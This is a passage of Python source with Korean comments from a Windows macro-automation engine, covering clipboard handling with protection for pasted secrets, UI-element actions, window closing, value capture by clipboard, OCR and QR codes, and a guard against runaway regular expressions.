        **한 번 실패했다고 매크로를 멈추지 않는다.** PC가 바쁠 때 클립보드를 지켜보는 다른 프로그램
        (휴대폰 연결·클립보드 기록 등)과 겹치면 넣는 도중에 WinError 1418(열려 있는 클립보드가 없음)이
        나서, 붙여넣기 한 번 때문에 매크로 전체가 '오류로 정지'했다(실측: 창 기준 붙여넣기를 수백 번
        돌리던 중 실제로 남). 처음부터 짧게 다시 한다 - 평소에는 첫 시도에 끝나 시간이 들지 않는다."""
        for attempt in range(attempts):
            try:
                return MacroEngine._set_clipboard_text_once(text, sensitive, private)
            except OSError:
                if attempt == attempts - 1:
                    raise
                time.sleep(0.01 * (attempt + 1))

    @staticmethod
    def _set_clipboard_text_once(text, sensitive=False, private=False):
        """클립보드에 한 번 넣는다(실패하면 OSError/RuntimeError) → 넣은 뒤의 클립보드 순번. 다시 하기는
        _set_clipboard_text가 맡는다. `sensitive`면 클립보드 기록·클라우드 동기화·감시 프로그램이 건너뛰라는
        형식을 **같은 열기 안에서** 함께 단다(닫은 뒤에 달면 기록은 이미 가져간 뒤다)."""
        if not hasattr(ctypes, "windll"):
            raise RuntimeError("클립보드 붙여넣기는 Windows에서만 사용할 수 있습니다.")
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        kernel32.GlobalAlloc.argtypes = [wintypes.UINT, ctypes.c_size_t]
        kernel32.GlobalAlloc.restype = wintypes.HANDLE
        kernel32.GlobalLock.argtypes = [wintypes.HANDLE]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [wintypes.HANDLE]
        kernel32.GlobalFree.argtypes = [wintypes.HANDLE]
        user32.SetClipboardData.argtypes = [wintypes.UINT, wintypes.HANDLE]
        user32.SetClipboardData.restype = wintypes.HANDLE

        opened = False
        for _attempt in range(10):
            if user32.OpenClipboard(None):
                opened = True
                break
            time.sleep(0.02)
        if not opened:
            raise RuntimeError("다른 프로그램이 클립보드를 사용 중입니다.")

        handle = None
        transferred = False
        try:
            if not user32.EmptyClipboard():
                raise ctypes.WinError()
            raw = str(text).encode("utf-16-le") + b"\x00\x00"
            handle = kernel32.GlobalAlloc(0x0002, len(raw))  # GMEM_MOVEABLE
            if not handle:
                raise ctypes.WinError()
            pointer = kernel32.GlobalLock(handle)
            if not pointer:
                raise ctypes.WinError()
            try:
                ctypes.memmove(pointer, raw, len(raw))
            finally:
                kernel32.GlobalUnlock(handle)
            if not user32.SetClipboardData(13, handle):  # CF_UNICODETEXT
                raise ctypes.WinError()
            transferred = True  # Windows owns the handle after SetClipboardData succeeds.
            if sensitive:
                MacroEngine._mark_clipboard_private(user32, kernel32)
            elif private:
                MacroEngine._mark_clipboard_private(user32, kernel32, HISTORY_CLIPBOARD_FORMATS)
        finally:
            user32.CloseClipboard()
            if handle and not transferred:
                kernel32.GlobalFree(handle)
        return MacroEngine._clipboard_sequence()

    @staticmethod
    def _mark_clipboard_private(user32, kernel32, names=SECRET_CLIPBOARD_FORMATS):
        """열린 클립보드에 '기록·동기화하지 말 것' 형식(값 0인 DWORD)을 단다. 못 달아도 붙여넣기는 계속한다 -
        아래 비우기가 한 번 더 막는다."""
        user32.RegisterClipboardFormatW.argtypes = [wintypes.LPCWSTR]
        user32.RegisterClipboardFormatW.restype = wintypes.UINT
        for name in names:
            try:
                fmt = user32.RegisterClipboardFormatW(name)
                block = kernel32.GlobalAlloc(0x0002, 4)
                if not fmt or not block:
                    continue
                pointer = kernel32.GlobalLock(block)
                if pointer:
                    ctypes.memmove(pointer, b"\x00\x00\x00\x00", 4)
                    kernel32.GlobalUnlock(block)
                if not user32.SetClipboardData(fmt, block):
                    kernel32.GlobalFree(block)
            except Exception:
                continue

    @staticmethod
    def _clipboard_sequence():
        """클립보드 내용이 바뀔 때마다 늘어나는 Windows 순번. 모르면 None."""
        try:
            return int(ctypes.windll.user32.GetClipboardSequenceNumber())
        except Exception:
            return None

    def _forget_secret_clipboard(self, sequence):
        """붙여넣은 보안 키를 클립보드에 남기지 않는다. 잠시 뒤 **그사이 아무도 클립보드를 안 바꿨으면** 비운다 -
        사용자가 그 틈에 복사한 것은 지우지 않는다. 그때까지는 '변수에 값 저장(클립보드)'이 그 값을 변수에 담지 못한다."""
        if not isinstance(sequence, int):
            return
        self._secret_clipboard_seq = sequence

        def clear():
            try:
                if MacroEngine._clipboard_sequence() == sequence and ctypes.windll.user32.OpenClipboard(None):
                    try:
                        ctypes.windll.user32.EmptyClipboard()
                    finally:
                        ctypes.windll.user32.CloseClipboard()
                    if getattr(self, "_clip_own_seq", None) == sequence:
                        self._clip_own_seq = MacroEngine._clipboard_sequence()   # 비운 것도 매크로가 한 일이다
            except Exception:
                pass
            finally:
                if getattr(self, "_secret_clipboard_seq", None) == sequence:
                    self._secret_clipboard_seq = None

        timer = threading.Timer(SECRET_CLIPBOARD_CLEAR_SECONDS, clear)
        timer.daemon = True
        timer.start()

    def _note_input_target(self, hwnd=None, paste=False):
        """⌨️ 키·붙여넣기를 보내기 직전, 받는 창이 키보드 보안이 도는 PC의 브라우저거나 원격·가상 PC 창이면 이번 실행에서
        한 번 알린다(4차 점검 C2·C3). 막지는 않는다 - 조회·이동·다운로드는 되는 곳이 많다."""
        noted = getattr(self, "_input_target_noted", None)
        if noted is None:
            noted = self._input_target_noted = set()
        if {"keysec", "remote"} <= noted or self.dry_run:
            return
        try:
            proc = window_utils.window_process_name(hwnd or window_utils.foreground_window()).lower()
        except Exception:
            return
        if paste and proc in REMOTE_CLIENT_PROCESSES and "remote" not in noted:
            noted.add("remote")
            if self.update_status:
                self.update_status(
                    "🖥 원격·가상 PC 창에 붙여넣습니다. 원격 PC가 클립보드 공유를 차단하면 이전 클립보드 내용이 "
                    "입력됩니다 - 처음 실행할 때 입력된 텍스트를 확인하세요.")
        elif proc in BROWSER_PROCESSES and "keysec" not in noted:
            try:
                guard = window_utils.keyboard_security_running()
            except Exception:
                guard = ""
            if guard:
                noted.add("keysec")
                message = ("🏦 이 PC에 키보드 보안 프로그램이 실행 중입니다(" + guard + "). 은행·관공서의 비밀번호·인증서 암호·"
                           "보안 키패드 입력란에는 RUNNIVE가 전송한 키·붙여넣기가 입력되지 않거나 다른 값이 입력될 수 있습니다. 비밀번호 입력란은 직접 입력하세요. "
                           "비밀번호가 여러 번 틀리면 계정이 잠길 수 있으니 로그인 액션에는 다시 시도를 사용하지 마세요.")
                self._note_run_issue("warn", "keyboard_security", message)
                if self.update_status:
                    self.update_status(message)

    def _save_user_clipboard(self):
        """이번 실행의 첫 붙여넣기 직전, 사용자의 클립보드 글자를 기억한다(4차 점검 B5). 글자가 아니면(그림·파일) 기억하지 않는다."""
        if getattr(self, "_clip_saved", None) is not None:
            return
        text = None
        try:
            if self._clipboard_has_text():
                text = MacroEngine._get_clipboard_text()
        except Exception:
            text = None
        self._clip_saved = {"text": text}

    def _restore_user_clipboard(self):
        """실행이 끝나면, 매크로가 마지막으로 넣은 뒤 **아무도 클립보드를 안 바꿨을 때만** 사용자의 글자를 되돌린다.
        잠시 기다린다 - 마지막 Ctrl+V를 대상 프로그램이 아직 읽기 전에 되돌리면 옛 글자가 붙여넣어진다.
        그사이 사람·매크로의 Ctrl+C가 새로 복사했으면 그것을 지우지 않는다."""
        saved, self._clip_saved = getattr(self, "_clip_saved", None), None
        if not saved or saved.get("text") is None or getattr(self, "_clip_own_seq", None) is None:
            return

        def restore():
            own = getattr(self, "_clip_own_seq", None)
            if own is None or MacroEngine._clipboard_sequence() != own:
                return
            try:
                # 원래 글은 이미 기록에 있다 - 되돌린 것이 기록에 한 번 더 쌓이지 않게 한다.
                MacroEngine._set_clipboard_text(saved["text"], private=True)
            except Exception as e:
                self._warn_step("실행 전 클립보드 복원 실패", e, once_key="restore_clipboard")
            finally:
                self._clip_own_seq = None

        timer = threading.Timer(SECRET_CLIPBOARD_CLEAR_SECONDS, restore)
        timer.daemon = True
        timer.start()

    def _clipboard_holds_secret(self):
        sequence = getattr(self, "_secret_clipboard_seq", None)
        return sequence is not None and MacroEngine._clipboard_sequence() == sequence

    def _mentions_secret(self, template):
        """글 틀에 `${비밀:…}`이나 이번 실행의 비밀 입력이 들어 있는가."""
        for match in PLACEHOLDER_RE.finditer(str(template or "")):
            name = match.group(1).strip()
            if name.startswith(SECRET_PREFIX) or name in (getattr(self, "_run_secret_inputs", None) or {}):
                return True
        return False

    @staticmethod
    def _get_clipboard_text():
        """클립보드의 글자를 읽는다. _set_clipboard_text의 짝이며, 같은 이유로 새 의존성을
        쓰지 않고 ctypes만 쓴다. 글자가 아니면(그림 등) 빈 문자열."""
        if not hasattr(ctypes, "windll"):
            raise RuntimeError("클립보드 읽기는 Windows에서만 사용할 수 있습니다.")
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        kernel32.GlobalLock.argtypes = [wintypes.HANDLE]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [wintypes.HANDLE]
        user32.GetClipboardData.argtypes = [wintypes.UINT]
        user32.GetClipboardData.restype = wintypes.HANDLE

        opened = False
        for _attempt in range(10):
            if user32.OpenClipboard(None):
                opened = True
                break
            time.sleep(0.02)
        if not opened:
            raise RuntimeError("다른 프로그램이 클립보드를 사용 중입니다.")
        try:
            handle = user32.GetClipboardData(13)  # CF_UNICODETEXT
            if not handle:
                return ""
            pointer = kernel32.GlobalLock(handle)
            if not pointer:
                return ""
            try:
                return ctypes.c_wchar_p(pointer).value or ""
            finally:
                kernel32.GlobalUnlock(handle)
        finally:
            user32.CloseClipboard()

    def _ui_element_action(self, action, bg):
        """🧩 창에 연결된 사이클 안에서 요소를 **종류·이름으로** 찾아 누르거나 값을 넣는다(ui_elements 참고).

        - 찾기: 기다리는 시간(timeout) 안에 하나로 정해질 때까지 다시 본다. 없거나 여럿이면 누르지 않는다.
        - 누르기: 요소에 '누르기' 명령이 있으면 그것으로(마우스를 안 쓴다 - 단 Windows가 그 창을 맨 앞으로
          가져온다, 2026-11-16 실측 5/5). 없으면 요소 가운데를 평소 클릭 길로
          누른다 - 배경 입력이면 창에 메시지로, 아니면 묶은 창 확인(_guard_bound_input)을 거친 실제 클릭.
        - 값 넣기: 입력칸의 값 바꾸기 명령(ValuePattern)으로만 넣는다. 지원하지 않는 칸에 키를 쳐서 흉내 내지
          않는다(엉뚱한 곳에 글자가 들어갈 수 있다). 넣은 뒤 다시 읽어 다르면 실패다.
        못 하면 not_found_action(기본 멈춤)대로 하고 실패 기록을 남긴다."""
        import ui_elements
        name = action.get("name") or "요소"
        op = action.get("op") or "click"
        role = str(action.get("element_role") or "").strip()
        el_name = str(action.get("element_name") or "").strip()
        el_id = str(action.get("element_id") or "").strip()
        what = ui_elements.describe(action)
        stop = (action.get("not_found_action") or "stop") == "stop"

        def give_up(kind, why, detail=None):
            if self.update_status:
                self.update_status(f"🧩 '{name}': {why} ({'정지' if stop else '건너뜀'})")
            self._record_failure(kind, why, detail=detail, outcome="매크로 정지" if stop else "이 액션을 건너뜀",
                                 action=action)
            if stop:
                self.is_running = False
                raise MacroTriggerException()

        hwnd = self._current_bound_hwnd
        if not hwnd:
            give_up("window_not_found", "앱 화면 요소는 창에 연결된 사이클 안에서만 찾을 수 있습니다. 사이클의 창 바인딩을 켜세요.")
            return
        if not role or not (el_name or el_id):
            give_up("target_not_found", "찾을 요소의 종류와 이름이 비어 있습니다.")
            return
        timeout = self._positive_or_default(action.get("timeout", 10.0), 10.0) * unit_to_seconds_multiplier(
            action.get("timeout_unit", "s"))
        found = ui_elements.locate(hwnd, role, el_name, el_id, timeout=timeout,
                                   should_stop=lambda: not self.is_running)
        if found.status == "stopped":
            return
        detail = {"찾은 요소": what, "대기한 시간": f"{timeout:g}초"}
        if found.status == "unavailable":
            give_up("ui_automation_unavailable", "이 PC에서 Windows 접근성 기능(UI Automation)을 불러오지 못했습니다.",
                    {**detail, "원인": found.error})
            return
        if found.status == "ambiguous":
            give_up("target_not_found", f"{what}이(가) 창 안에 {found.count}개 있어 어느 것인지 정할 수 없습니다.", detail)
            return
        if found.status != "found":
            why = f"{what}을(를) 창 안에서 찾지 못했습니다."
            if found.error:
                detail["원인"] = found.error
            give_up("target_not_found", why, detail)
            return
        element = found.element
        if op == "set_value":
            text = self._expand_placeholders(action.get("value") or "", label=name, secret_inputs=True)
            done, result, error = ui_elements.call_bounded(lambda: element.set_value(text), 10.0,
                                                         lambda: not self.is_running)
            if not self.is_running:
                return
            if error is not None or not done:
                give_up("element_action_failed", f"{what}에 값을 입력하지 못했습니다.",
                        {**detail, "원인": f"{type(error).__name__}: {error}" if error else "응답 없음(10초)"})
                return
            reasons = {"unsupported": "값 입력을 지원하지 않는 칸입니다", "readonly": "읽기 전용 칸입니다",
                       "mismatch": "추가한 뒤 다시 읽어 보니 값이 다릅니다"}
            if result in reasons:
                give_up("element_action_failed", f"{what}: {reasons[result]}.", detail)
            return
        done, invoked, error = ui_elements.call_bounded(element.invoke, 10.0, lambda: not self.is_running)
        if not self.is_running:
            return
        if error is not None or not done:
            give_up("element_action_failed", f"{what}을(를) 누르지 못했습니다.",
                    {**detail, "원인": f"{type(error).__name__}: {error}" if error else "응답 없음(10초)"})
            return
        if invoked:
            return
        done, point, error = ui_elements.call_bounded(element.center, 10.0, lambda: not self.is_running)
        if not self.is_running:
            return
        if error is not None or not done or not point:
            give_up("element_action_failed", f"{what}이(가) 화면에 보이지 않아 누를 수 없습니다.", detail)
            return
        x, y = point
        if bg:
            bg_hwnd, cl, ct = bg
            self._send_input(window_utils.send_background_click, bg_hwnd, int(x) - cl, int(y) - ct)
        else:
            self._guard_bound_input((x, y))
            self._send_input(pyautogui.click, x=int(x), y=int(y))

    def _close_window_action(self, action):
        """🪟 창을 닫는다. 대상은 세 가지 중 하나다.

        - foreground: 지금 맨 앞에 있는 창
        - bound:      이 사이클에 바인딩된 창
        - match:      제목/프로세스 이름으로 찾은 창

        **프로세스를 죽이지 않는다**(window_utils.close_window 참고). 닫아 달라고 부탁할
        뿐이라, 저장하지 않은 내용이 있으면 그 프로그램이 평소처럼 물어본다.
        """
        target = action.get("target") or "match"
        label = action.get("name") or "창 닫기"
        hwnd = None
        described = ""
        try:
            if target == "foreground":
                hwnd = window_utils.foreground_window()
                described = "맨 앞 창"
            elif target == "bound":
                hwnd = self._current_bound_hwnd
                described = "'창 안에서' 창"
            else:
                title = self._expand_placeholders(
                    action.get("title_pattern") or "", label=label).strip()
                process = self._expand_placeholders(
                    action.get("process_name") or "", label=label).strip() or None
                if not title and not process:
                    self._step_failed(action, 
                        f"'{label}': 닫을 창의 제목이나 프로그램 이름이 필요합니다",
                        ValueError("title_pattern"), once_key=f"close_notarget:{label}")
                    return
                # 제목 없이 프로세스만 준 경우도 받아준다("메모장 창을 전부 닫아".
                # resolve_window는 빈 제목을 거절하므로 find_windows를 직접 쓴다).
                found = window_utils.find_windows(title, process)
                hwnd = found[0]["hwnd"] if found else None
                described = f'"{title or process}"'
        except MacroTriggerException:
            raise            # 위에서 '실패하면 멈추기'로 멈췄다 - 창 찾기 실패로 다시 세지 않는다
        except Exception as exc:
            self._step_failed(action, f"'{label}': 닫을 창을 찾지 못했습니다", exc,
                                 once_key=f"close_find:{label}")
            return

        if not hwnd:
            # 이미 닫혀 있는 것은 실패가 아니다 - 매크로를 멈출 이유가 없다.
            if self.update_status:
                self.update_status(f"🪟 닫을 창이 없습니다({described}) — 건너뜁니다.")
            return

        if not window_utils.close_window(hwnd):
            self._step_failed(action, f"'{label}': 창에 닫기 요청을 전송하지 못했습니다",
                                 RuntimeError(str(described)), once_key=f"close_send:{label}")
            return

        # 보냈다고 닫힌 것이 아니다. 예전에는 보내자마자 "창을 닫았습니다"라고 말했는데,
        # 실측해보니 그림판은 그 순간 "작업을 저장하시겠습니까?"를 띄우고 그대로 서 있었다.
        # 로그만 보는 사람은 닫힌 줄 알고 다음 단계를 짠다 - 그러면 그 뒤가 전부 어긋난다.
        deadline = self._now() + CLOSE_WINDOW_CONFIRM_SECONDS
        while self._now() < deadline and self.is_running:
            if window_utils.window_is_gone(hwnd):
                if self.update_status:
                    self.update_status(f"🪟 창을 닫았습니다: {described}")
                return
            time.sleep(0.15)

        if self.update_status:
            # 실패가 아니다. 저장 여부를 묻는 중이면 **사람이 답해야** 닫힌다 - 그게 이
            # 액션이 프로세스를 죽이지 않는 이유이기도 하다. 그래서 멈추지 않고 알리기만 한다.
            self.update_status(
                f"🪟 {described}에 닫기를 요청했지만 창이 아직 열려 있습니다"
                " — 저장 여부를 확인하는 중일 수 있습니다(사용자가 답해야 닫힙니다).")

    def _capture_value(self, action):
        """📥 값을 변수에 담는다 - 화면 글자(OCR) / 클립보드 / 현재 시각 / 직접 입력.

        **네 개를 각각 액션으로 만들지 않은 이유**: 하는 일이 "어딘가에서 글자를 가져와
        변수에 넣는다"로 똑같고, 액션 종류가 늘수록 사용자가 고를 것도 늘어난다.
        출처만 고르게 하면 나중에 출처를 더해도 화면이 복잡해지지 않는다.
        """
        var_name = str(action.get("var_name") or "").strip()
        if not var_name:
            self._step_failed(action, "값을 저장할 변수 이름이 비어 있습니다",
                                 ValueError("var_name"), once_key="capture_novar")
            return
        source = action.get("source") or "clipboard"
        label = action.get("name") or "변수에 값 저장"
        try:
            if source == "clipboard":
                if self._clipboard_holds_secret():
                    # 방금 붙여넣은 보안 키가 아직 클립보드에 있다 - 담으면 비밀이 변수(파일·화면)로 샌다.
                    self._log_and_notify(
                        f"'{label}': 클립보드에 방금 붙여넣은 보안 키가 있어 변수에 저장하지 않습니다",
                        ValueError("보안 키는 변수에 저장할 수 없습니다"), once_key=f"capture_secret_clip:{label}")
                    self._capture_refused(action, label, "클립보드에 방금 붙여넣은 보안 키가 있어 변수에 저장하지 않았습니다.")
                    return
                seq = self._clipboard_sequence()
                if seq and seq == getattr(self, "_clip_seq_seen", None):
                    # 매크로가 마지막으로 클립보드를 쓰거나 읽은 뒤 바뀐 것이 없다 = 복사가 안 됐다(늦었거나, 원격·가상 PC의
                    # 클립보드가 막혔거나). 예전엔 이전 값(앞 행 주문번호 등)을 그대로 담았다(4차 점검 A5).
                    raise ValueError("복사한 내용이 클립보드에 오지 않았습니다 - 복사가 늦었거나 원격·가상 PC의 "
                                     "클립보드가 차단됐을 수 있습니다(같은 복사를 두 번 저장하는 것도 이 경우에 해당합니다)")
                value = self._get_clipboard_text()
                if not value and not self._clipboard_has_text():
                    # 그림 등 글자가 아닌 것 - 빈 값으로 기존 값을 덮지 않는다(도움말의 약속).
                    raise ValueError("클립보드에 텍스트가 없습니다(이미지·파일 등)")
                if seq:
                    self._clip_seq_seen = seq
                # 엑셀 칸을 복사하면 끝에 줄바꿈이 붙는다 - "홍길동\r\n"이 '= 홍길동' 조건을 거짓으로 만들었다.
                value = value.rstrip("\r\n")
            elif source == "timestamp":
                fmt = action.get("format") or "%Y-%m-%d %H:%M:%S"
                value = time.strftime(fmt)
            elif source == "literal":
                # 직접 적은 글자에도 `${변수}`가 통해야 한다 - 이게 되어야 "변수 두 개를
                # 합쳐 세 번째 변수 만들기"가 액션 하나로 끝난다.
                raw = action.get("value") or ""
                if self._refuses_secret_into_variable(
                        raw, var_name=var_name, label=label,
                        once_key=f"capture_secret:{label}"):
                    # 도움말의 약속대로 그 액션에서 멈춘다 - 예전엔 return만 하고 다음 단계로 갔다.
                    self._capture_refused(action, label, "보안 키(${비밀:…})는 변수에 저장할 수 없습니다.")
                    return
                value = self._expand_placeholders(
                    raw, label=label, allow_secrets=False)
            elif source == "screen_text":
                value = self._read_screen_text(action)
            elif source in ("qr", "barcode"):
                value = self._read_screen_code(action, source)
            else:
                raise ValueError(f"알 수 없는 값 출처입니다: {source}")
        except MacroTriggerException:
            raise            # 멈춤(비밀 거절 등)은 실패 처리로 삼키지 않는다
        except Exception as exc:
            # 값을 못 가져왔는데 조용히 빈 문자열을 넣으면, 뒤따르는 조건이 전부
            # "빈 값"으로 판단되며 매크로가 엉뚱하게 흘러간다.
            self._log_and_notify(f"'{label}': 값을 가져오지 못했습니다({source})", exc,
                                 once_key=f"capture_fail:{label}")
            # 못 읽었으면 변수는 그대로 두고(빈 값으로 덮지 않는다) **실패로 남긴다**. 새로 만드는 변수에 값 저장은
            # '실패하면 정지'가 기본이다(on_error=stop) - 예전엔 조용히 넘어가 앞 행의 값이 다음 단계에 입력됐다(4차 점검 A5).
            # 칸이 없는 옛 액션은 예전처럼 계속 간다(실행 끝의 '확인할 것'에는 남는다).
            choice = self._on_error_choice(action, f"'{label}': 값을 가져오지 못했습니다. {exc}")
            self._record_failure(
                "capture_failed", f"'{label}': 값을 가져오지 못했습니다({source}) - 변수 '{var_name}'은(는) 그대로입니다.",
                detail=str(exc), outcome=self.ON_ERROR_OUTCOME.get(choice, "계속 진행"), action=action)
            self._after_on_error(choice)
            return

        self.variables[var_name] = value
        self._mark_variable_changed(var_name)
        shown = shown_text(value)
        if self.update_status:
            self.update_status(f"📥 {var_name} := \"{shown}\"")


    def _key_not_sent(self, action, combo):
        """키가 안 눌렸는데 '끝까지 돎'으로 끝나면 결과가 조용히 틀린다(곱하기가 빠진 계산, 2026-11-01 실측).
        실패로 남겨 실행 끝의 '확인할 것'에 보인다. 실패 처리 칸이 없는 액션은 변수에 값 저장처럼 계속 가고, 정해 두면 따른다."""
        why = f"키 '{combo}'를 전송하지 못했습니다."
        choice = self._on_error_choice(action, why)
        self._record_failure("key_not_sent", why, outcome=self.ON_ERROR_OUTCOME.get(choice, "계속 진행"), action=action)
        self._after_on_error(choice)

    def _capture_refused(self, action, label, why):
        """변수에 값 저장이 비밀을 지키려고 거절했다 - 그 액션에서 멈춘다(실패 기록과 함께)."""
        self._record_failure("capture_refused", f"'{label}': {why}", outcome="매크로 정지", action=action)
        self._after_on_error("stop")

    @staticmethod
    def _clipboard_has_text():
        """클립보드에 글자 형식이 있나(그림·파일만 있으면 False). 확인할 수 없으면 True(막지 않는다)."""
        try:
            user32 = ctypes.windll.user32
            return bool(user32.IsClipboardFormatAvailable(13) or user32.IsClipboardFormatAvailable(1))
        except Exception:
            return True

    def _read_screen_code(self, action, kind):
        """화면의 QR/바코드를 읽어 그 **내용**을 돌려준다.

        OCR과 다르다. OCR은 글자 모양을 추측하지만 이런 코드는 오류 정정이 들어 있어
        읽히면 정확하다 - 주문번호·송장번호·제품 시리얼처럼 한 글자만 틀려도 소용없는
        값에는 OCR보다 이쪽이 맞다.

        **새 라이브러리를 쓰지 않는다.** 이미 있는 opencv-python에 QRCodeDetector와
        barcode.BarcodeDetector가 들어 있다.
        """
        import cv2
        import numpy as np

        screenshot, ox, oy = self._grab_screen()
        regions = action.get("search_regions") or []
        images = []
        if not regions:
            images.append(screenshot)
        else:
            origin = (ox, oy)
            for raw in regions:
                region = self._region_to_image(raw, screenshot, origin)
                if not region:
                    continue
                x1, y1, x2, y2 = region
                x1, y1 = max(0, int(x1)), max(0, int(y1))
                x2 = min(screenshot.width, int(x2))
                y2 = min(screenshot.height, int(y2))
                if x2 > x1 and y2 > y1:
                    images.append(screenshot.crop((x1, y1, x2, y2)))

        found = []
        for image in images:
            gray = cv2.cvtColor(np.array(image.convert("RGB")), cv2.COLOR_RGB2GRAY)
            if kind == "qr":
                detector = cv2.QRCodeDetector()
                # 여러 개를 읽는 쪽을 먼저 쓴다. 화면에 코드가 하나뿐이라도 결과는 같고,
                # 둘 이상일 때 조용히 하나만 집어오는 일이 없다.
                result = detector.detectAndDecodeMulti(gray)
                if result and result[0]:
                    found.extend([t for t in (result[1] or []) if t])
                else:
                    text = detector.detectAndDecode(gray)[0]
                    if text:
                        found.append(text)
            else:
                detector = cv2.barcode.BarcodeDetector()
                result = detector.detectAndDecode(gray)
                if result and result[0]:
                    found.extend([t for t in (result[1] or []) if t])

        if not found:
            raise ValueError(
                f"화면에서 {'QR 코드' if kind == 'qr' else '바코드'}를 찾지 못했습니다")

        # 여러 개 찾았을 때 무엇을 줄지는 사용자가 정한다. 말없이 하나를 고르면
        # "왜 저 값이지"를 알 수 없다.
        if len(found) > 1 and (action.get("on_multiple") or "first") == "all":
            return "\n".join(found)
        return found[0]

    def _read_screen_text(self, action):
        """화면(또는 지정한 영역)의 글자를 OCR로 읽어 그대로 돌려준다.

        조건 평가와 달리 소문자로 바꾸거나 공백을 지우지 않는다 - 조건은 '있느냐'만 보지만
        여기서 읽은 값은 사용자가 그대로 쓰게 되므로 원문이어야 한다."""
        self._warn_if_korean_unreadable(None, f"'{action.get('name') or '화면 텍스트 읽기'}'")
        layout = action.get("ocr_layout") if action.get("ocr_layout") in OCR_LAYOUTS else "joined"

        def perform_ocr(image):      # 줄·칸을 살리려면 단어 상자로 읽는다(4차 점검 D2)
            if layout == "joined":
                return globals()["perform_ocr"](image)
            return ocr_layout_text(perform_ocr_boxes(image), layout)
        screenshot, ox, oy = self._grab_screen()
        raw_regions = action.get("search_regions") or []
        if not raw_regions:
            text = perform_ocr(screenshot).strip()
            if not text and LAST_OCR_ERROR:
                self._warn_step(f"🔤 '{action.get('name') or '화면 텍스트 읽기'}'에서 텍스트를 읽지 못했습니다(OCR 오류)",
                                     RuntimeError(LAST_OCR_ERROR), once_key="ocr_failed_read")
            return text
        origin = (ox, oy)
        parts = []
        for raw in raw_regions:
            region = self._region_to_image(raw, screenshot, origin)
            if not region:
                continue
            x1, y1, x2, y2 = region
            x1, y1 = max(0, int(x1)), max(0, int(y1))
            x2 = min(screenshot.width, int(x2))
            y2 = min(screenshot.height, int(y2))
            if x2 <= x1 or y2 <= y1:
                continue
            parts.append(perform_ocr(screenshot.crop((x1, y1, x2, y2))).strip())
        text = "\n".join(p for p in parts if p)
        if not text and LAST_OCR_ERROR:
            # 글자가 없는 것이 아니라 **읽지 못했다** - 빈 값으로 조용히 담지 않는다고 말한다.
            self._warn_step(f"🔤 '{action.get('name') or '화면 텍스트 읽기'}'에서 텍스트를 읽지 못했습니다(OCR 오류)",
                                 RuntimeError(LAST_OCR_ERROR), once_key="ocr_failed_read")
        return text

    # ── ✂️ 텍스트 가공 ────────────────────────────────────────────────
    #
    # OCR이나 클립보드로 가져온 값은 **거의 언제나 그대로는 못 쓴다.** 화면에는
    # "합계 12,340원"이라고 적혀 있는데 필요한 것은 12340이고, 파일 이름에는 날짜가
    # 붙어 있는데 필요한 것은 앞부분뿐이다. 이 액션이 없으면 읽어오는 기능이 반쪽이다.
    #
    # 변수에 값 저장(_capture_value)과 나란한 짝이다. 그쪽은 "바깥에서 가져와 변수에 넣는다",
    # 이쪽은 "이미 가진 값을 손봐서 변수에 넣는다". 그래서 화면 구성도 같다 -
    # 무엇을(재료) → 어떻게(연산) → 어디에(변수).

    # 결과가 **숫자로 담기는** 연산들. 담고 나서 크기 비교(>=, <)를 바로 걸 수 있어야
    # 하는데, 글자로 담으면 조건 쪽에서 "글자라서 크기 비교를 할 수 없습니다"가 된다.
    _TEXT_OPS_NUMERIC = ("number", "length", "count")
    _TEXT_OPS = ("trim", "upper", "lower", "replace", "extract", "number",
                 "substring", "split", "length", "count")

    TEXT_MAX_PATTERN = 500
    TEXT_MAX_INPUT = 1024 * 1024
    # 정규식은 글자가 길수록 되짚기가 급격히 늘어난다. 평범한 화면 글자·클립보드는
    # 이 한도 근처에도 못 간다 - 여기 닿았다면 재료를 잘못 넣은 것이다.
    TEXT_MAX_REGEX_INPUT = 100_000

    # ⚠️ **정규식에 시간 제한을 걸 수 없다.** 별도 스레드에서 돌리고 join(timeout)으로
    # 재는 방법을 먼저 넣었다가 실측에서 걷어냈다: 파이썬의 re는 도는 동안 GIL을 놓지
    # 않아서, 폭주하는 식 하나가 **인터프리터 전체를 얼린다.** 시간을 재는 쪽 스레드도
    # 같이 멈추므로 제한이 아예 동작하지 않는다(`(a+)+$`에 40글자면 이미 몇 분이다).
    # 그 상태에서는 F10(정지)도 안 먹고 앱 창도 안 그려진다.
    #
    # 그래서 **막지 못할 것은 애초에 받지 않는다.** 폭주의 거의 전부는 "반복 안의 반복"
    # 한 가지 모양에서 나오므로, 그 모양이면 실행 전에 거절하고 어떻게 고치면 되는지
    # 알려준다. 완벽한 판별은 아니지만(그건 불가능하다), 실수로 만들어지는 폭탄은
    # 이 모양이고 사용자는 자기가 적은 식을 고칠 수 있다.
    @staticmethod
    def _nested_quantifier(pattern):
        """"반복 안의 반복"이 있으면 그 자리(대략)를 돌려준다. 없으면 None.

        `(a+)+`, `(\\d*)*`, `((x|y)+)*`처럼 **반복되는 괄호 안에 또 반복이 있는** 모양만
        본다. `(cat|dog)+`나 `[0-9]+`는 정상이므로 통과시킨다."""
        depth_has_repeat = [False]     # 0번은 괄호 바깥
        index, length = 0, len(pattern)
        in_class = False

        def repeat_at(pos):
            r"""pos에 있는 것이 '무제한 반복' 기호면 그 길이를, 아니면 0을.

            **바깥쪽 반복은 무제한일 때만 위험하다.** `(\d{1,3}\.){1,4}`처럼 바깥이
            횟수로 묶여 있으면 갈래가 아무리 늘어도 3^4 = 81가지에서 멈춘다(실측: 정상).
            그래서 여기서는 `{1,4}` 같은 것을 반복으로 세지 않는다."""
            if pos >= length:
                return 0
            if pattern[pos] in "*+":
                return 1
            if pattern[pos] == "{":
                brace = re.match(r"\{\d*,\}", pattern[pos:])
                return len(brace.group(0)) if brace else 0
            return 0

        def inner_repeat_at(pos):
            """pos에 있는 것이 '안쪽에서 갈래를 만드는 반복'이면 그 길이를, 아니면 0을.

            바깥쪽과 규칙이 다르다. 안쪽은 **횟수로 묶여 있어도 갈래가 셋 이상이면**
            바깥의 무제한 반복과 곱해져 폭주한다. 실측으로 선을 그었다:

                (a{1,3})+  갈래 3 -> 💥 폭주        (a{1,2})+  갈래 2 -> 정상
